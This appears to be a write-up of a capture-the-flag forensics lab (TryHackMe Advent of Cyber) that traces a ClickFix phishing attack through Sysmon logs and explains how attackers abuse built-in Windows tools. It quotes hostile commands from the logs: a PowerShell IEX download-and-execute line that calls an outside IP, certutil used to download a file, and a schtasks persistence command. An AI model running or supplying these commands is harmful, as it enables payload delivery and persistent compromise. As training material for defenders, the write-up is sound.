THM - Advent of Cyber 2026 Day 18: Homemade
Category: Living Off the Land (LOLBins) / Windows Forensics
Difficulty: Easy

Tools Used

* Windows Event Viewer
* Sysmon logs (.evtx)
* CyberChef (Base64 / UTF-16LE decoding)

Steps

1. Learned how the attack started: a phishing email led to a fake CAPTCHA page (ClickFix technique) that silently copied a PowerShell command to the clipboard, then tricked the victim into pasting and running it via Win+R — no malicious attachment or exploit involved.
2. Opened `task3-logs.evtx` and reviewed Sysmon Event ID 1 (process creation) — confirmed `explorer.exe` spawned `powershell.exe` directly, consistent with a manually pasted Run-dialog command.
3. Decoded the Base64-encoded PowerShell command (CyberChef: "From Base64" → "Decode Text" UTF-16LE) to reveal a fileless download-and-execute pattern: `IEX (New-Object Net.WebClient).DownloadString('http://179.197.236.7/update.ps1')` — confirmed via Event ID 3 (network connection) that the connection succeeded.
4. Opened `task4-logs.evtx` to investigate the second stage. Searched Event ID 1 for `certutil.exe` and found it abused with `-urlcache -split -f` — flags that let a certificate-cache tool download and save a file instead of its intended purpose.
5. Checked Event ID 11 (file created) and found the downloaded payload written to `C:\Windows\stage2.exe`.
6. Opened `task5-logs.evtx`, filtered for Event ID 1, and found a scheduled task created via `schtasks.exe`: `/create /sc onlogon /tn WindowsUpdateCheck /tr C:\Windows\stage2.exe /ru SYSTEM /f` — persistence disguised as a legitimate-looking Windows Update task, set to run `stage2.exe` as SYSTEM on every logon.

What I Learned

* LOLBins (Living Off the Land Binaries) are legitimate, pre-installed tools — PowerShell, certutil, schtasks — abused for malicious purposes, which makes them nearly invisible to signature-based antivirus since nothing "foreign" is introduced.
* A fileless attack (IEX + DownloadString) runs code straight from memory, never touching disk, so file-scanning AV has nothing to catch at that stage.
* certutil.exe's `-urlcache` flag is meant for certificate caching but can be repurposed to download arbitrary files — spotting this requires looking at the full flag combination, not just the process name.
* Scheduled tasks are a common persistence mechanism; attackers disguise them with names mimicking legitimate system tasks (e.g. "WindowsUpdateCheck") to blend in.
* Detecting LOLBin abuse requires correlating parent process, command-line arguments, and destination/network activity together — the process name alone is never enough to call it malicious.
* Base64-encoded PowerShell commands are a common obfuscation layer; decoding them (watching for UTF-16LE encoding specifically) is a core skill for reading Sysmon logs.
